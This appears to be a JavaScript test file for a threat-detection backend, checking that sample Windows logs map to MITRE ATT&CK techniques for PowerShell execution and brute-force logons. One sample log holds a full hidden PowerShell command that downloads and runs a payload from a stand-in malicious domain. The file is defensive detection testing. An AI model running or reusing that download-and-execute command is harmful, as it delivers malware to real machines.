import test from 'node:test';
import assert from 'node:assert/strict';

const sampleLogs = [
  {
    raw: "2026-07-19T08:30:12Z Sysmon EventID=1 (ProcessCreate) Image=\"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe\" CommandLine=\"powershell.exe -ExecutionPolicy Bypass -NoProfile -WindowStyle Hidden -Command (New-Object System.Net.WebClient).DownloadFile('http://malicious-domain.com/payload.exe', 'C:\\Users\\Public\\payload.exe'); Start-Process 'C:\\Users\\Public\\payload.exe'\"",
    eventType: 'ProcessCreate',
    processName: 'powershell.exe',
    sourceIp: '185.220.101.5',
    severity: 'HIGH',
  },
  {
    raw: '2026-07-19T08:31:05Z Security EventID=4625 TargetUserName="administrator" WorkstationName="DC-01" SubStatus="0xC000006A" ipAddress="185.220.101.5"',
    eventType: 'Failed User Logon',
    sourceIp: '185.220.101.5',
    severity: 'HIGH',
  },
];

test('MITRE mapping includes execution and credential access for malicious PowerShell activity', async () => {
  const { runAttackDetectionAndMITRE } = await import('./backend/api.ts');
  const { alerts, mappings } = runAttackDetectionAndMITRE(sampleLogs);

  assert.ok(alerts.length > 0, 'expected alerts to be generated');
  assert.ok(
    mappings.some((mapping) => /T1059/i.test(mapping.technique) || /PowerShell/i.test(mapping.technique)),
    'expected execution mapping for PowerShell activity'
  );
  assert.ok(
    mappings.some((mapping) => /T1110/i.test(mapping.technique)),
    'expected brute-force credential access mapping for repeated failed logons'
  );
});
